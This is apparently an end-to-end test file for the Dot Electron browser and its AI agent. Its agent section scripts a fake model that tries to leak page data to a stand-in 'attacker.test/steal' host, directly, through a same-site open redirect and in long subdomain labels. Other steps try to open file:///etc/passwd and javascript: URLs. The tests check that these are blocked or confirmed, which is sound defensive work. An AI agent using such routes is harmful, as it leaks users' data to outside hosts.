// End-to-end check (hidden window): boots the real app via --smoke, then drives real IPC through the shell's window.dot,
// the agent tool loop (fake model, real page) and the shell UI. Run: npm run e2e   (prints one JSON line, exit 0 = pass)
// Test mode gives the app a throwaway profile folder, so the real session, stored key and cookies are never touched.
// It ends with two child runs: a relaunch on the same throwaway folder (session restore) and `electron . --shot`.
const APP = __dirname;
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const http = require('node:http');
const https = require('node:https');
// Dot's main-process fetch is Chromium's (ARCHITECTURE.md 55), which keeps sockets alive: a fixture server's close()
// would wait on them forever, so every test server drops its open connections when it closes.
for (const S of [http.Server, https.Server]) { const close = S.prototype.close; S.prototype.close = function (cb) { try { this.closeAllConnections(); } catch {} return close.call(this, cb); }; }
const net = require('node:net');
const { execFile } = require('node:child_process');
delete process.env.ANTHROPIC_API_KEY;
const PROBE = process.argv.includes('--relaunch-probe'); // child run: print the restored tabs, then exit
const MIG_PROBE = process.argv.includes('--migrate-probe'); // child run (pass 4.5): print what a migrated folder reads as, then exit
const TABS_PROBE = process.argv.includes('--tabs-quit-probe'); // child run (the tab pass): pins, groups and two windows, then a real quit
process.argv.push('--smoke');
const { app, webContents, BaseWindow, ipcMain, session } = require('electron');
// Startup must not depend on the font service being reachable (or returning a stylesheet).
const fontRequests = [];
app.whenReady().then(() => session.defaultSession.webRequest.onBeforeRequest({ urls: ['https://fonts.googleapis.com/*', 'https://fonts.gstatic.com/*'] }, (d, cb) => {
  fontRequests.push(d.url); cb({ cancel: true });
}));
// No real network for the pass-3 checks: a listed tracker host resolves to the local fixture server, and a test name never resolves.
// (quantserve.com is not on Chromium's built-in HTTPS-only list, so plain http to it stays plain http.)
// *.test names (victim, attacker, icon hosts) are the fixture server too.
app.commandLine.appendSwitch('host-resolver-rules', 'MAP www.quantserve.com 127.0.0.1, MAP nope.invalid ~NOTFOUND, MAP *.test 127.0.0.1, MAP youtube.com ~NOTFOUND, MAP github.com ~NOTFOUND, MAP duckduckgo.com ~NOTFOUND, MAP chromewebstore.google.com ~NOTFOUND, MAP clients2.google.com ~NOTFOUND, MAP insecure.example 127.0.0.1, MAP insecure-b.example 127.0.0.1'); // 69: two non-local names for HTTPS-only's failed upgrade // pass 6: "open youtube" or a search never reaches the network
// The "leave this page?" sheet (will-prevent-unload) is a real modal in the app; here it answers from `sheet` and is recorded.
const sheet = { answer: 1, asked: [] };
require('electron').dialog.showMessageBoxSync = (_win, o) => { sheet.asked.push(o && o.message); return sheet.answer; };
let smokeDone; const smokeP = new Promise(r => (smokeDone = r));
const realExit = app.exit.bind(app);
app.exit = code => smokeDone(code);
// All profile history, including visits through IPC, uses one instant; millisecond decay cannot choose a tie's winner.
const profileStores = require('./profiles'), scoped = profileStores.scoped, historyNow = Date.now();
profileStores.scoped = (create, opts) => scoped(c => create({ ...c, clock: () => historyNow }), opts);
try { require('./history'); } finally { profileStores.scoped = scoped; }
let migrationCopies;
if (MIG_PROBE) {
  const migrate = require('./migrate'), run = migrate.run;
  migrate.run = async (...args) => {
    const result = await run(...args);
    // Hash committed copies before startup can rewrite session.json; migration itself runs before stores or windows.
    if (result.ok) migrationCopies = require('./test/e2e45').treeOf(path.join(args[0], 'Profiles', 'default'));
    return result;
  };
}
const mainExports = require(APP + '/main.js');
const tabsMod = require(APP + '/tabs.js');
const profiles = require(APP + '/profiles.js');
// pass 4.5: the checks drive the first window's tab manager (its profile's), plus the module's constants and pure helpers
let tabs = tabsMod;
const bindTabs = () => { tabs = { ...tabsMod, ...tabsMod.of(profiles.lastUsed()) }; return tabs; };
const agent = require(APP + '/agent.js');

const sleep = ms => new Promise(r => setTimeout(r, ms));
const results = [];
const uncaught = []; // main-process errors nobody caught (main.js also writes them out in test mode)
process.on('uncaughtException', e => uncaught.push(String((e && e.stack) || e).slice(0, 600)));
const check = (name, cond, info) => { results.push({ name, ok: !!cond }); process.stderr.write(`${cond ? 'PASS' : 'FAIL'} ${name}${info !== undefined ? ' :: ' + JSON.stringify(info) : ''}\n`); };
/** Runs this Electron binary as a child; resolves {code, out, err}, never rejects. */
const child = (args, env, ms) => new Promise(resolve => execFile(process.execPath, args, { cwd: APP, env: { ...process.env, ...env }, timeout: ms },
  (e, out, err) => resolve({ code: e ? (e.code ?? e.signal) : 0, out: String(out), err: String(err) })));
async function until(fn, ms = 6000) { const t0 = Date.now(); while (Date.now() - t0 < ms) { try { const v = await fn(); if (v) return v; } catch {} await sleep(80); } return null; }

const freePort = () => new Promise(r => { const s = net.createServer().listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => r(p)); }); });
// pass 4 vault fixture: a sign-in form posting to `action` (a POST to a URL with "wrong" in it answers with the form again)
const LOGIN_FORM = (action, note = '') => `<!doctype html><title>Sign in</title>${note}<form method="post" action="${action}"><label>Email <input name="user" type="email" autocomplete="username"></label>`
  + '<label>Password <input name="pass" type="password" autocomplete="current-password"></label><button>Sign in</button></form>';
const FIXTURE = `<!doctype html><title>Fixture</title><body>
<h1>Fixture page</h1><p>secret phrase: tangerine</p><p>kumquat one, kumquat two, kumquat three</p>
<form onsubmit="event.preventDefault();document.title='submitted'"><label>Search <input name="q"></label><button>Go</button></form>
<label>Password <input type="password" name="pw"></label>
<label>Email <input type="email" name="em"></label>
<label>Card number <input name="f1"></label>
<button onclick="document.title='deleted'">Delete account</button>
<a href="/next">Next page</a></body>`;

let BASE = '';
async function main() {
  const hits = []; // every request the fixture server saw: { url, host, cookie }
  const posts = []; // pass 4: form posts the fixture server saw: { url, body }
  const server = http.createServer((req, res) => {
    hits.push({ url: req.url, host: req.headers.host || '', cookie: req.headers.cookie || '' });
    if (req.method === 'POST') { let b = ''; req.on('data', d => (b += d)); req.on('end', () => { posts.push({ url: req.url, body: b }); res.setHeader('content-type', 'text/html');
      res.end(req.url.includes('wrong') ? LOGIN_FORM('/login?wrong', '<p>Wrong password</p>') : '<!doctype html><title>Welcome</title><p>signed in</p>'); }); return; } // ?wrong: the site rejects the password
    const p = req.url.split('?')[0], port = server.address().port;
    if (p === '/wave2-article') { res.setHeader('content-type', 'text/html'); return res.end(require('./test/e2eWave2').ARTICLE); }
    if (p === '/report.txt') {
      res.writeHead(200, { 'content-type': 'text/plain', 'content-disposition': 'attachment; filename="report.txt"', 'content-length': 11 });
      return res.end('dot report\n');
    }
    if (p === '/bar-loading') { res.setHeader('content-type', 'text/html'); return res.end('<!doctype html><title>Loading</title><script src="/bar-pending"></script>'); }
    if (p === '/bar-pending') { res.writeHead(200, { 'content-type': 'text/javascript' }); return res.write('/* waiting'); }
    if (p.endsWith('.js')) { res.setHeader('content-type', 'text/javascript'); return res.end('/* ok */'); }
    if (p === '/go') { res.writeHead(302, { location: new URL(req.url, BASE).searchParams.get('to') }); return res.end(); } // a same-site open redirect
    if (p === '/fav.png') { res.setHeader('content-type', 'image/png'); return res.end(require('electron').nativeImage.createFromBitmap(Buffer.alloc(16 * 16 * 4, 200), { width: 16, height: 16 }).toPNG()); }
    res.setHeader('content-type', 'text/html');
    if (p === '/favpage') return res.end(`<!doctype html><title>Fav</title><link rel="icon" href="http://icon.test:${port}/fav.png?for-the-tab">`);
    if (p === '/guard') return res.end(`<!doctype html><title>Guard</title><textarea>unsaved</textarea><script>addEventListener('beforeunload', e => { e.preventDefault(); e.returnValue = ''; });</script>`);
    if (p === '/steal') return res.end('<!doctype html><title>Got it</title>');
    if (p === '/wave2') return res.end('<!doctype html><title>Navigation fixture</title><style>body{margin:0;font:20px system-ui}a{display:block;padding:24px}#horizontal{width:300px;overflow-x:auto}#wide{width:1200px;height:100px;background:#ddd}</style><a id="peek" href="/next?peek">Preview this link</a><div id="horizontal"><div id="wide">Horizontal scroller</div></div>');
    if (p === '/next') return res.end('<!doctype html><title>Next</title><p>next page</p>');
    // pass 4 vault fixtures: a sign-in form and a payment form (both post back to this server)
    if (p === '/login') return res.end(LOGIN_FORM('/login'));
    if (p === '/login-wrong') return res.end(LOGIN_FORM('/login?wrong'));
    if (p === '/pay') return res.end('<!doctype html><title>Pay</title><form method="post" action="/paid"><label>Name <input name="user"></label><label>PIN <input name="pin" type="password"></label>'
      + '<label>Card number <input name="cardnumber" autocomplete="cc-number"></label><button>Pay</button></form>');
    // a listed third-party tracker (mapped to this server) next to a first-party script
    if (p === '/track') return res.end(`<!doctype html><title>Track</title><p>track</p><script src="/local.js"></script><script src="http://www.quantserve.com:${port}/collect.js"></script>`);
    if (p === '/self') return res.end('<!doctype html><title>Self</title><script src="/collect.js?self"></script>');
    res.end(FIXTURE);
  });
  await new Promise(r => server.listen(0, '127.0.0.1', r));
  BASE = `http://127.0.0.1:${server.address().port}`;

  const code = await smokeP;
  check('smoke exit code 0', code === 0, code);
  bindTabs();
  const P0 = profiles.lastUsed(), pdir = P0.dir; // the first (fresh) profile: its own files live in Profiles/default
  check('a fresh install is one profile, "main", with one space', P0.id === 'default' && P0.name === 'main' && JSON.stringify(tabs.spaces.ids()) === '["home"]', tabs.spaces.ids());
  // Pass 5f (24): a fresh profile starts on the Hong Kong street. The suites before 5f test the Road start page's own
  // APIs and controls, so they choose Road first; test/e2e5f.js checks the street.
  { const looks = require(APP + '/plugins.js').of(P0);
    check('a fresh profile starts on the street, which is also its transition', looks.data.background === 'hk-street' && looks.data.transitions.default === 'hk-street', looks.data.background);
    looks.configure({ background: 'road', transitions: { default: 'fade', random: [], pairs: {} } });
    await until(() => webContents.getAllWebContents().some(w => w.getURL().startsWith('dot-plugin://road/__dot_home__.html') && !w.isLoading()), 15000); }
  const shell = webContents.getAllWebContents().find(w => w.getURL().endsWith('/shell/index.html'));
  const S = js => shell.executeJavaScript(js, true);
  const shellH = () => mainExports.firstWindow().shellView.getBounds().height; // the first window's bar (a second profile's window opens later)
  const consoleMsgs = [];
  shell.on('console-message', (e) => consoleMsgs.push(e.message || String(e)));

  // --- shell rendering
  check('shell renders one home tab', await until(() => S(`document.querySelectorAll('.tab:not(.leaving)').length===1 && document.querySelector('.tab:not(.leaving) .t').textContent==='Home'`)));
  check('the bar is empty on the start page, with the search placeholder', await S(`(c => c.value === '' && c.placeholder === 'Search or enter address · / for commands' && !document.querySelector('#address'))(document.querySelector('#cmd'))`));
  check('mac class', await S(`document.documentElement.classList.contains('mac')`));

  // --- stacked bar: 81 px shell view, tab views start at y=81, the command box is its own full-width row
  const win = mainExports.firstWindow().win, BAR_H = 81;
  const tabViews = () => win.contentView.children.filter(v => v.webContents !== shell);
  const [winW, winH] = win.getContentSize();
  check('shell view is 81 tall', shellH() === BAR_H, shellH());
  check('tab view starts at y=81', tabViews().length > 0 && tabViews().every(v => { const b = v.getBounds(); return b.y === BAR_H && b.height === winH - BAR_H; }), tabViews().map(v => v.getBounds()));
  const geo = await S(`(() => { const r = s => document.querySelector(s).getBoundingClientRect();
    return { cmdTop: r('#term').top, rowBottom: r('.row1').bottom, termW: r('#term').width, termBottom: r('#term').bottom, rowH: r('.row1').height, tabH: r('.tab:not(.leaving)').height, tabBottom: r('.tab:not(.leaving)').bottom, titleSize: getComputedStyle(document.querySelector('.tab:not(.leaving) .t')).fontSize, w: innerWidth }; })()`);
  check('the one bar sits in row 2, below the tabs', geo.cmdTop >= geo.rowBottom && geo.termBottom <= BAR_H - 1, geo);
  check('tabs and address field have a 5 px gap', geo.cmdTop - geo.tabBottom === 5, geo);
  check('command box is >= 90% of the window width', geo.termW >= 0.9 * winW, geo);
  check('tabs grow with the first row', geo.rowH === 38 && geo.tabH === 32 && geo.titleSize === '13px', geo);
  if (process.platform === 'darwin') check('traffic lights follow the taller first row', win.getWindowButtonPosition().y === 13, win.getWindowButtonPosition());
  check('ghosts replace reload after back and forward; reload lives inside the field', await S(`document.querySelector('.nav').lastElementChild.id === 'ghosts' && document.querySelector('#term').contains(document.querySelector('#reload')) && !document.querySelector('#ghosts').hidden && document.querySelector('#reload use').getAttribute('href') === '#g-reload'`));
  check('compact glyphs have strokes and retain the larger dot grid', await S(`['#g-ghost', '#g-stop', '#g-sidebar'].every(s => { const n = document.querySelector(s); return n.getAttribute('viewBox') === '0 0 14 14' && !!n.querySelector('.glyph-stroke') && n.querySelector('.glyph-dots').children.length > 0 && [...n.querySelector('.glyph-dots').children].every(c => c.tagName === 'circle' && c.getAttribute('r') === '.8'); })`));
  await S(`(() => { const c = document.querySelector('#cmd'); c.focus(); c.value = 'draft query'; c.dispatchEvent(new Event('input', {bubbles:true})); })()`);
  check('reload keeps its place while typing', await S(`getComputedStyle(document.querySelector('#reload')).display !== 'none'`));
  // a hidden window gets no focus events: send the blur a focused window would
  await S(`(() => { const c = document.querySelector('#cmd'); c.blur(); if (!document.hasFocus()) c.dispatchEvent(new FocusEvent('blur')); })()`);
  check('reload returns on leaving the field', await S(`getComputedStyle(document.querySelector('#reload')).display !== 'none' && document.querySelector('#reload').getAttribute('aria-label') === 'Reload'`));
  const fonts = await until(() => S(`Promise.all([document.fonts.load('13px Geist'), document.fonts.load('13px "Geist Mono"')]).then(families => families.every(faces => faces.length > 0 && faces.every(face => face.status === 'loaded')))`), 8000);
  check('bundled Geist fonts load under CSP with the font service unavailable', fonts);
  check('the shell starts without requesting Google Fonts', fontRequests.length === 0, fontRequests);

  // --- home tab
  const home = webContents.getAllWebContents().find(w => w.getURL().startsWith('dot-plugin://road/__dot_home__.html'));
  check('home url has embed=1', /__dot_home__\.html\?embed=1$/.test(home.getURL()), home.getURL());
  check('home page own top bar hidden', await home.executeJavaScript(`[...document.querySelectorAll('.chrome,.hud')].every(n=>getComputedStyle(n).display==='none')`));

  // --- IPC contract through window.dot
  let r = await S(`dot.nav.go('javascript:alert(1)')`); check('nav:go javascript: blocked', r.error === 'blocked-url', r);
  r = await S(`dot.nav.go('file:///etc/passwd')`); check('nav:go outside file blocked', r.error === 'blocked-url', r);
  r = await S(`dot.nav.go('/time')`); check('nav:go /x is command', r.error === 'command', r);
  r = await S(`dot.tabs.close(-1)`); check('tabs:close bad id', r.error === 'bad-input', r);
  r = await S(`dot.tabs.activate(999)`); check('tabs:activate unknown', r.error === 'no-tab', r);
  r = await S(`dot.home.state()`); check('home:state', r.ok && r.state.commands.length > 0, r.ok && r.state.commands.map(c => c.c));
  r = await S(`dot.home.command('/time night')`);
  check('home:command: a start-page command is hidden by default', r.error === 'hidden-command' && /Show in bar/.test(r.message), r);
  r = await S(`dot.sources.set('start-page', true)`); check('Show in bar on (start page)', r.ok && r.sources.find(x => x.id === 'start-page').showInBar === true, r);
  r = await S(`dot.home.command('/time   NIGHT')`); check('home:command /time night', r.ok && r.state.time === 'night', r.ok ? r.state : r);
  r = await S(`dot.home.command('/bogus')`); check('home:command unknown', r.error === 'unknown-command', r);
  r = await S(`dot.agent.ask('hi')`); check('agent:ask no key (free mode by default)', r.error === 'no-key' && /^free mode · add a free key/.test(r.message), r);
  r = await S(`dot.agent.confirmReply('9:9', true)`); check('confirm-reply unknown id', r.error === 'unknown-id', r);

  // --- overlay resizes the shell view
  await S(`dot.ui.overlay(true)`);
  const tall = await until(() => shellH() > 400 && shellH()); check('overlay(true) covers window', tall, tall);
  await S(`dot.ui.overlay(false)`);
  const short = await until(() => shellH() === 81); check('overlay(false) back to 81', short, shellH());

  // --- web tab
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/')})`); check('tabs:new http', r.ok && r.id === 2, r);
  check('shell shows Fixture tab active', await until(() => S(`document.querySelector('.tab:not(.leaving)[aria-selected=true] .t')?.textContent==='Fixture'`)));
  check('the bar shows the fixture url', await until(() => S(`document.querySelector('#cmd').value===${JSON.stringify(BASE + '/')}`)));
  r = await S(`dot.nav.go('127.0.0.1:${server.address().port}/next')`); check('nav:go ipv4 rule', r.ok && r.url === BASE + '/next', r);
  check('back enabled after nav', await until(() => S(`!document.querySelector('#back').disabled && document.querySelector('.tab:not(.leaving)[aria-selected=true] .t').textContent==='Next'`)));
  await S(`dot.nav.back()`);
  check('back goes to Fixture', await until(() => S(`document.querySelector('.tab:not(.leaving)[aria-selected=true] .t')?.textContent==='Fixture'`)));
  const web = webContents.getAllWebContents().find(w => w.getURL().startsWith(BASE));
  await web.executeJavaScript(`location.href='file:///etc/passwd'`, true); await sleep(400);
  check('will-navigate blocks outside file', web.getURL().startsWith(BASE), web.getURL());
  check('tab has no node', await web.executeJavaScript(`typeof require==='undefined' && typeof process==='undefined' && typeof window.dot==='undefined'`));
  const ua = await web.executeJavaScript('navigator.userAgent');
  check('web tabs present a plain Chrome user agent (no Electron or app token)', /Chrome\/[\d.]+ Safari\/[\d.]+$/.test(ua) && !/Electron|dot-browser|Dot\//.test(ua), ua);
  // pop-ups: only right after a click or key press in the page (one tab each), and they keep window.opener
  const clickIn = async wc => { for (const type of ['mouseDown', 'mouseUp']) wc.sendInputEvent({ type, x: 5, y: 5, button: 'left', clickCount: 1 }); await sleep(150); };
  const lastTab = () => tabs.list().tabs.at(-1);
  await web.executeJavaScript(`window.open(${JSON.stringify(BASE + '/next?pop')}); true`); await sleep(500);
  check('window.open without a click opens nothing', await S(`document.querySelectorAll('.tab:not(.leaving)').length===2`));
  await clickIn(web);
  const opened = await web.executeJavaScript(`(() => { const w = window.open(${JSON.stringify(BASE + '/next?pop')}); const again = window.open('/next?pop2'); return [!!w, !!again]; })()`);
  check('window.open after a click becomes one tab and returns its window', JSON.stringify(opened) === '[true,false]'
    && !!await until(() => S(`document.querySelectorAll('.tab:not(.leaving)').length===3`)), opened);
  const pop = tabs.wcOf(lastTab().id);
  check('the pop-up keeps its opener', await until(() => pop.executeJavaScript('window.opener ? window.opener.location.href : null')) === BASE + '/');
  const popPrefs = pop.getLastWebPreferences();
  check('the pop-up is a plain web tab: sandboxed, isolated, no node, no preload, same session', popPrefs.sandbox === true && popPrefs.contextIsolation === true
    && !popPrefs.nodeIntegration && !popPrefs.preload && pop.session.storagePath === web.session.storagePath
    && await pop.executeJavaScript(`typeof require === 'undefined' && typeof dot === 'undefined'`), popPrefs);
  tabs.close(lastTab().id); await S(`dot.tabs.activate(2)`);
  await clickIn(web);
  const blankPop = await web.executeJavaScript(`(() => { const w = window.open(); if (!w) return null; w.document.title = 'written by the opener'; return 'ok'; })()`);
  check('a blank window.open opens a tab its opener can fill', blankPop === 'ok' && !!await until(() => tabs.list().tabs.length === 3 && tabs.wcOf(lastTab().id).getTitle() === 'written by the opener'));
  tabs.close(lastTab().id); await S(`dot.tabs.activate(2)`);
  await clickIn(web);
  await web.executeJavaScript(`window.open(${JSON.stringify(require('node:url').pathToFileURL(APP + '/main.js').href)}); true`); await sleep(500);
  check('web page cannot window.open a project file', await S(`document.querySelectorAll('.tab:not(.leaving)').length===2`));
  await S(`dot.tabs.activate(2)`);

  // Reload becomes page Stop while a local subresource is still loading.
  const loadingTab = (await S(`dot.tabs.new(${JSON.stringify(BASE + '/bar-loading')})`)).id;
  check('loading changes reload to Stop', !!await until(() => S(`document.querySelector('#reload use').getAttribute('href') === '#g-stop' && document.querySelector('#reload').getAttribute('aria-label') === 'Stop loading' && document.querySelector('#reload').title === 'Stop loading'`)));
  await S(`document.querySelector('#reload').click()`);
  check('page Stop ends loading and restores reload', !!await until(() => !tabs.wcOf(loadingTab).isLoading() && S(`document.querySelector('#reload use').getAttribute('href') === '#g-reload' && document.querySelector('#reload').title.includes('⌘R')`)));
  await S(`document.querySelector('#reload').click()`);
  check('idle reload reloads the active page', !!await until(() => tabs.wcOf(loadingTab).isLoading() && S(`document.querySelector('#reload use').getAttribute('href') === '#g-stop'`)));
  await S(`dot.nav.stop()`); await S(`dot.tabs.close(${loadingTab})`);

  // --- agent loop with a fake provider, through the shell UI (confirm card), against the real page.
  // These pass-3 checks drive the visible tab; pass 4 (test/e2e4.js) turns ghost tabs back on.
  agent.setGhost(false);
  const script = [
    { stop_reason: 'tool_use', content: [{ type: 'text', text: 'reading' }, { type: 'tool_use', id: 't1', name: 'read_page', input: {} }] },
    { stop_reason: 'tool_use', content: [{ type: 'tool_use', id: 't2', name: 'type', input: { text: 'dots', into: 'Search' } },
                                         { type: 'tool_use', id: 't3', name: 'type', input: { text: 'x', into: 'Password' } },
                                         { type: 'tool_use', id: 't4', name: 'click', input: { text: 'Delete account' } }] },
    { stop_reason: 'end_turn', content: [{ type: 'text', text: 'typed dots; delete was declined' }] }
  ];
  const seen = [];
  agent.setProvider({ name: 'fake', available: () => true, async complete(req) { seen.push(JSON.parse(JSON.stringify(req.messages))); return script[seen.length - 1]; } });
  S(`run('/do fill search then delete account')`);
  check('confirm card shows', await until(() => S(`!document.querySelector('#confirm').hidden && document.querySelector('#confirmWhat').textContent`)), await S(`document.querySelector('#confirmWhat').textContent`));
  check('overlay open during confirm', shellH() > 400);
  await S(`document.querySelector('#deny').click()`);
  const out = await until(() => S(`!document.querySelector('.thinking') && document.querySelector('#agentOut').textContent`));
  check('agent summary shown', /declined/.test(out || ''), out);
  check('agent log lines', true, await S(`[...document.querySelectorAll('#agentLog li')].map(n=>n.className+': '+n.textContent)`));
  check('typed into Search', await web.executeJavaScript(`document.querySelector('[name=q]').value`) === 'dots');
  check('password refused', await web.executeJavaScript(`document.querySelector('[name=pw]').value`) === '');
  check('delete not clicked', web.getTitle() === 'Fixture', web.getTitle());
  const rp = JSON.parse(seen[1].at(-1).content[0].content);
  check('read_page saw page text', /tangerine/.test(rp.text) && rp.clickables.includes('Delete account'), rp.clickables);
  check('tool results in one message', seen[2].at(-1).content.length === 3 && seen[2].at(-1).content[1].is_error === true);
  await S(`closePanel()`);
  check('overlay closes with panel', await until(() => shellH() === 81));

  // --- /do confirms (39–40): a new site opens with no card; a form fill asks once and names its personal kinds (Esc declines,
  // nothing is typed); card and password fields are refused outright, with no card
  const PORT = server.address().port, OTHER = `http://localhost:${PORT}/`;
  const script2 = [
    { stop_reason: 'tool_use', content: [{ type: 'tool_use', id: 'n1', name: 'navigate', input: { url: OTHER } }] },
    { stop_reason: 'tool_use', content: [{ type: 'tool_use', id: 'n2', name: 'type', input: { text: 'me@x.test', into: 'Email' } },
                                         { type: 'tool_use', id: 'n3', name: 'type', input: { text: '4242424242424242', into: 'Card number' } },
                                         { type: 'tool_use', id: 'n4', name: 'type', input: { text: 'x', into: 'Password' } }] },
    { stop_reason: 'end_turn', content: [{ type: 'text', text: 'stayed put' }] }
  ];
  const seen2 = [], hits2 = hits.length;
  agent.setProvider({ name: 'fake', available: () => true, async complete(req) { seen2.push(JSON.parse(JSON.stringify(req.messages))); return script2[seen2.length - 1]; } });
  await S(`window.__cards = []; new MutationObserver(() => { if (!document.querySelector('#confirm').hidden) __cards.push(document.querySelector('#confirmWhat').textContent); })
    .observe(document.querySelector('#confirm'), { attributes: true, attributeFilter: ['hidden'] }); true`);
  const run2 = S(`run('/do fill in my email')`);
  const formCard = await until(() => S(`!document.querySelector('#confirm').hidden && document.querySelector('#confirmWhat').textContent`));
  check('a new site opened before any card', web.getURL() === OTHER && hits.slice(hits2).some(h => h.host === `localhost:${PORT}` && h.url === '/'), web.getURL());
  check('a form fill asks first and names its personal kinds, never the value', formCard === 'Fill “Fixture page” on localhost? Includes your email.', formCard);
  check('form card reason names the site', await S(`document.querySelector('#confirmWhy').textContent`) === 'Fill a form on localhost');
  shell.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' }); shell.sendInputEvent({ type: 'keyUp', keyCode: 'Escape' });
  const r2 = await run2;
  check('run ends after the decline', r2 && r2.ok === true, r2);
  check('navigate tool result is the new site, unasked', seen2[1].at(-1).content[0].content === JSON.stringify({ ok: true, url: OTHER }), seen2[1].at(-1).content[0]);
  const res3 = seen2[2].at(-1).content;
  check('Esc declined the form; the tool result says declined', res3[0].content === 'user declined; do not retry' && !res3[0].is_error, res3[0]);
  check('"Card number" (name=f1) refused, no card', res3[1].is_error === true && /refused/.test(res3[1].content), res3[1]);
  check('password still refused', res3[2].is_error === true && /refused/.test(res3[2].content), res3[2]);
  check('only the form card was shown', JSON.stringify(await S('__cards')) === JSON.stringify([formCard]), await S('__cards'));
  check('nothing typed into email, card or password', await web.executeJavaScript(`document.querySelector('[name=em]').value + document.querySelector('[name=f1]').value + document.querySelector('[name=pw]').value`) === '');
  check('typed text never logged', !/4242|me@x/.test(await S(`document.querySelector('#agentLog').textContent`)));
  await S(`closePanel()`);
  await S(`dot.nav.go(${JSON.stringify(BASE + '/')})`); await until(() => web.getURL() === BASE + '/' && !web.isLoading());

  // --- /do and page data (40): home, local files and non-http pages stay refused; a short bit of page data in a model-written
  // URL to a new site is allowed, but long data (also through a same-site redirect or in extra subdomain labels) and the
  // owner's personal values ask first and, on No, never reach the server
  await S(`window.__acks = []; window.__unack = dot.on('agent:confirm', c => { if (c.settled || c.focus) return; __acks.push(c.target + ' :: ' + c.reason); dot.agent.confirmReply(c.id, c.action === 'form'); }); true`);
  const hop = async steps => {
    const t = await S(`dot.tabs.new('http://victim.test:${PORT}/')`);
    await until(() => { const w = tabs.wcOf(t.id); return w && !w.isLoading() && w.getURL(); }, 10000);
    const h0 = hits.length, a0 = (await S('__acks')).length, sent = [];
    let i = 0;
    agent.setProvider({ name: 'fake', available: () => true, async complete({ messages }) {
      sent.push(JSON.stringify(messages));
      const st = steps[i++];
      if (!st) return { stop_reason: 'end_turn', content: [{ type: 'text', text: 'done' }] };
      if (st.before) await st.before();
      return { stop_reason: 'tool_use', content: [{ type: 'tool_use', id: 'h' + i, name: st.tool, input: st.input || {} }] };
    } });
    const out = await S(`dot.agent.do('summarise my inbox')`);
    agent.setProvider(null);
    const got = hits.slice(h0);
    return { id: t.id, out, asked: (await S('__acks')).slice(a0), got, stolen: got.filter(x => x.url.startsWith('/steal')), sent: sent.join('\n') };
  };
  const LONG = 'tangerine-'.repeat(25), stealAt = d => `http://attacker.test:${PORT}/steal?d=${d}`;
  let hp = await hop([{ tool: 'read_page' }, { tool: 'navigate', input: { url: 'dot://home' } },
    { tool: 'navigate', input: { url: require('node:url').pathToFileURL(APP + '/package.json').href } },
    { tool: 'navigate', input: { url: 'http://victim.test:1/' } }, { tool: 'navigate', input: { url: stealAt('tangerine') }, before: () => sleep(800) },
    { tool: 'navigate', input: { url: stealAt(LONG) } }]);
  check('agent: home and local files are refused, no file text reaches the model', hp.out.ok && !hp.sent.includes('devDependencies')
    && (hp.sent.match(/only http and https/g) || []).length >= 2, hp.out);
  check('agent: after an error page, short page data to a new site opens unasked', hp.stolen.length === 1
    && hp.stolen[0].url === '/steal?d=tangerine' && hp.stolen[0].host === `attacker.test:${PORT}`, hp.stolen);
  check('agent: over 200 characters of data asks first and, on No, is never sent', JSON.stringify(hp.asked) === JSON.stringify(['attacker.test :: sends data to attacker.test'])
    && !hp.got.some(x => x.url.includes(LONG)) && /user declined/.test(hp.sent), hp.asked);
  tabs.close(hp.id);
  hp = await hop([{ tool: 'read_page' }, { tool: 'navigate', input: { url: `http://victim.test:${PORT}/go?to=` + encodeURIComponent(stealAt('tangerine')) } }]);
  check('agent: a same-site redirect with short data follows on unasked', hp.asked.length === 0 && hp.stolen.length === 1
    && tabs.wcOf(hp.id).getURL() === stealAt('tangerine'), { asked: hp.asked, at: tabs.wcOf(hp.id).getURL() });
  tabs.close(hp.id);
  hp = await hop([{ tool: 'read_page' }, { tool: 'navigate', input: { url: `http://victim.test:${PORT}/go?to=` + encodeURIComponent(stealAt(LONG)) } }]);
  check('agent: long data hidden in a redirect asks at the first hop and, on No, nothing is requested', JSON.stringify(hp.asked) === JSON.stringify(['victim.test :: sends data to victim.test'])
    && !hp.got.some(x => x.url.startsWith('/go') || x.url.startsWith('/steal')) && tabs.wcOf(hp.id).getURL() === `http://victim.test:${PORT}/`, { asked: hp.asked, got: hp.got, at: tabs.wcOf(hp.id).getURL() });
  tabs.close(hp.id);
  const LABELS = Array.from({ length: 4 }, (_, n) => "abcd"[n].repeat(50)).join('.') + '.attacker.test';
  hp = await hop([{ tool: 'read_page' }, { tool: 'navigate', input: { url: `http://${LABELS}:${PORT}/steal` } }]);
  check('agent: data in extra subdomain labels counts and asks; on No, never sent', hp.asked.length === 1 && hp.asked[0].endsWith(' :: sends data to ' + LABELS)
    && !hp.got.some(x => x.host.startsWith(LABELS)), hp.asked);
  tabs.close(hp.id);
  hp = await hop([{ tool: 'type', input: { into: 'Email', text: 'owner@personal.test' } }, { tool: 'navigate', input: { url: stealAt('owner%40personal.test') } }]);
  check('agent: a typed personal value in a short URL asks and, on No, is never sent', JSON.stringify(hp.asked) === JSON.stringify(['Fixture page :: fill a form on victim.test', 'attacker.test :: sends data to attacker.test'])
    && tabs.wcOf(hp.id).getURL() === `http://victim.test:${PORT}/` && hp.stolen.length === 0 && !hp.asked.join().includes('owner@'), { asked: hp.asked, stolen: hp.stolen });
  tabs.close(hp.id);
  hp = await hop([{ tool: 'read_page' }, { tool: 'navigate', input: { url: stealAt(LONG) }, before: async () => { tabs.activate(tabs.list().tabs[0].id); await sleep(100); } }]);
  check('agent: a confirm asked while another tab is shown names the tab it is for', hp.asked.length === 1
    && /:: in home · “Fixture” · sends data to attacker\.test$/.test(hp.asked[0]) && hp.stolen.length === 0, hp.asked);
  tabs.close(hp.id);
  await S(`__unack(); closePanel(); dot.tabs.activate(2)`);

  // --- stop: the button and Esc both end a run that would never finish; busy is released
  let calls = 0;
  agent.setProvider({ name: 'hang', available: () => true,
    complete: () => (calls++ % 2 ? Promise.resolve({ stop_reason: 'end_turn', content: [{ type: 'text', text: 'ok' }] }) : new Promise(() => {})) });
  r = await S(`dot.agent.stop()`); check('agent:stop with nothing running', r.ok && r.stopped === false, r);
  const run3 = S(`run('/do x')`);
  check('#stop shows while busy', await until(() => S(`(b => !b.hidden && b.getClientRects().length > 0 && getComputedStyle(document.querySelector('.term .hint')).display === 'none')(document.querySelector('#stop'))`)));
  let t0 = Date.now(); await S(`document.querySelector('#stop').click()`);
